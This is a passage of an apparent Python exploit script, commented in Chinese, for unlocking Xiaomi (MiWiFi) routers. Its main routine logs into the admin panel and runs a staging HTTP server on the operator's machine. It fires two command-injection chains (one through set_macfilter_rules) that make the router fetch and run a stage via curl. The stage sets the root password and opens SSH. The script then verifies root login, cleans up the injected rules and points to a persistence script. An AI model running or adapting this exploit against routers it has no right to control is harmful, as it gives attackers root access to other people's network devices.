                print('[i] 22 端口开着但密码不对，继续走注入流程（会把 root 密码设为指定值）')

    ok, reason = r.login(webpw)
    if not ok:
        print('[-] 后台登录失败：%s\n    管理密码错误会被路由器临时锁定，请核对密码后隔一分钟再试。' % reason)
        return 2
    if args.check:
        client_check()
        print('RESULT: CHECK OK')
        return 0

    lhost = args.lhost or local_ip_for(host)
    if not lhost:
        print('[-] 无法确定本机 IP，请用 --lhost 指定路由器能访问到的本机地址')
        return 1
    # ---- 选回连端口：避开本机防火墙（Windows 非管理员加不了规则，优先借用已放行的端口）
    port, notes, fw_state, fw = pick_local_port(args.port)
    for n in notes:
        print(n if n.startswith('[') else '[i] ' + n)
    if fw_state == 'blocked' and args.fw_rule != 'off':
        blocks = (fw or {}).get('blocks', 0)
        print('[i] 需要管理员权限给本机放行入站 TCP %d：即将弹出 UAC 确认框，请点“是”%s'
              % (port, '（同时删除以前误点“取消”给 python 加的阻止规则）' if blocks else ''))
        okfw, why = fw_allow_elevated(port, drop_blocks=blocks > 0)
        print(('[i] ' + why) if okfw else ('[!] 自动放行未成功：%s' % why))
        if okfw:
            fw_state = 'ok' if fw_port_allowed(windows_firewall_ports(), port) else 'blocked'

    files = {}
    try:
        srv = StageServer(port, files)
    except OSError as e:
        print('[-] 本机端口 %d 无法监听（%s），换一个 --port（并放行防火墙）' % (port, e))
        return 1
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print('[*] 临时 HTTP 服务 0.0.0.0:%d；路由器将回连 http://%s:%d/S' % (port, lhost, port))
    if fw_state != 'ok':
        print('[i] 注意：这个端口未能确认已放行入站。若弹出“Windows 安全中心警报”请点“允许访问”；'
              '若始终没有回连，用管理员执行：\n'
              '    netsh advfirewall firewall add rule name="%s" dir=in action=allow protocol=TCP localport=%d'
              % (FW_RULE_NAME, port))

    def wait_stage(timeout):
        end = time.time() + timeout
        while time.time() < end:
            if srv.seen('/DONE'):
                return True
            time.sleep(0.3)
        return srv.seen('/DONE')

    order = {'auto': ['b', 'a'], 'a': ['a'], 'b': ['b']}[args.chain]
    fetched = False
    any_route = False
    rules = []
    stage_b = build_stage(rootpw, lhost, port)
    stage_a = build_stage(rootpw, lhost, port, 'rm -f /tmp/.miwifi_s')
    for ch in order:
        print('\n=== 注入链 %s ===' % ch.upper())
        if ch == 'b':
            files['/S'] = stage_b
            st = chain_b(r, lhost, port)
            if st == 404:
                print('[-] 接口不存在（该固件没有这条路由）')
                continue
            any_route = True
            fetched = wait_stage(args.wait)
            if not fetched:
                print('[!] 链 B 未完成（未收到 /DONE）；回连记录: %s' % [p for _, p in srv.hits])
                if st == 0:
                    print('[i] 接口请求超时：注入已发出，但路由器连不上电脑的回连端口（payload 里的 curl 还在等）')
        else:
            files['/S'] = stage_a
            for attempt in (chain_a, chain_a_post):
                st, used = attempt(r, lhost, port)
                rules += used
                if st == 404:
                    print('[-] 接口不存在（该固件没有 set_macfilter_rules）')
                    break
                any_route = True
                if wait_stage(args.wait):
                    fetched = True
                    break
                print('[!] 未完成；回连记录: %s' % [p for _, p in srv.hits])
        if fetched:
            break

    time.sleep(1.5)
    ok, backend, detail = verify_ssh(host, 'root', rootpw, args.ssh_port, tries=3)
    srv.shutdown()
    srv.server_close()
    if rules:
        cleanup_rules(r, rules)

    print('\n回连记录: %s' % ' '.join(p for _, p in srv.hits))
    if ok:
        print('[+] SSH 校验通过：root 登录成功，id -u = 0（后端 %s）' % backend)
        if not fetched:
            print('[i] 注意：本次注入链没有成功（接口不存在/未回连），SSH 可用是因为路由器之前已经解锁')
        print('RESULT: SUCCESS  →  %s  密码: %s%s' % (
            ssh_cmd(client_check(), host, args.ssh_port), rootpw if generated else mask(rootpw),
            '（自动生成，请记下）' if generated else ''))
        print('[i] /etc 是内存盘，重启后 SSH 会消失 —— 请继续执行 router/persist.sh 做固化（见 AGENTS.md）')
        return 0
    if not any_route:
        print('[-] 两条链的接口都不存在：该固件已修补。可尝试降级到有漏洞的旧固件后再来（见 README“已知固件”）。')
        return 3
    if not srv.hits:
        print('[-] 路由器没有来拉取 stage。排查：① 本机防火墙入站(Windows 用上面的 netsh；macOS 允许 python 接受入站)'
              ' ② 路由器是否开了 AP 隔离/访客网络 ③ --lhost 是否为同网段 IP ④ 该固件两条链都已修补')
        if sys.platform.startswith('win'):
            print('[i] 如果刚才弹出过“Windows 安全中心警报”并且点了“允许访问”，现在直接重新运行一次即可；'
                  '点了“取消”的话，重新运行时脚本会检测到并请求删除那条阻止规则')
        return 4
    if not fetched:
        print('[-] 路由器拉取了 stage 但没有跑完（没有 /DONE 回调）。看回连记录；可换 --chain 再试一次。')
        return 3
    print('[-] stage 已执行但 SSH 用新密码登录失败：%s\n    可能：旧 dropbear 不接受该密码算法/ passwd 非交互失败。'
          '请安装 paramiko 后重试：pip install paramiko' % detail)
    return 5


if __name__ == '__main__':
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
